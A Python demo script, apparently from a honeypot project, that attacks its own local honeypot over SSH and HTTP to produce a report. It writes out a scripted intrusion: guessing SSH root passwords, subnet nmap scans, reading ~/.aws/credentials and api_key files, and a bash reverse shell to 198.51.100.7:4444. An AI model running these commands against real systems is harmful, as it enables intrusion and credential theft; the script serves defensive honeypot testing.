"""Breaks into a private honeypot over real SSH, HTTP and FTP, then writes the report."""
from __future__ import annotations

import asyncio
import re
from pathlib import Path

import asyncssh

from . import report
from .services import Config, Honeypot
from .store import Store


async def http_get(port: int, path: str) -> str:
    r, w = await asyncio.open_connection("127.0.0.1", port)
    w.write(f"GET {path} HTTP/1.1\r\nHost: portal\r\nUser-Agent: demo\r\n\r\n".encode())
    text = (await r.read()).decode()
    w.close()
    return text


async def run(data: Path, out: Path, delay: float = 0.1, show=print) -> list[Path]:
    store = Store(data)
    pot = Honeypot(store, Config(ssh_port=0, http_port=0, ftp_port=0, pasv_ports=(0, 0), delay=delay))
    await pot.start()
    ssh, http, _ = pot.ports()
    try:
        show("== HTTP: ask for a file that does not exist yet")
        show(await http_get(http, "/.env"))
        conn = None
        for guess in ("123456", "admin", "toor"):
            try:
                conn = await asyncssh.connect("127.0.0.1", ssh, username="root", password=guess, known_hosts=None,
                                              client_keys=None, agent_path=None, config=None)
                show(f"== SSH: root / {guess} got in")
                break
            except asyncssh.PermissionDenied:
                show(f"== SSH: root / {guess} rejected")

        async def sh(line: str) -> str:
            text = (await conn.run(line)).stdout
            show(f"\n# {line}\n{text}", end="")
            return text

        await sh("whoami; uname -a; ip a")
        net = re.search(r"inet (10\.\d+\.\d+)\.", await sh("ip a"))[1]
        await sh(f"nmap -p 6379 {net}.0/24")
        await sh("grep -rn api_key /opt")
        await sh("cat ~/.aws/credentials")
        await sh(f"nmap -p 6379 {net}.0/24")
        await sh("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1")
        await sh(f"nmap -p 6379 {net}.0/24")
        conn.close()
        await conn.wait_closed()
    finally:
        await pot.stop()
    attacker = next(iter(store.index["ips"].values()))
    return report.write(store, attacker, out)
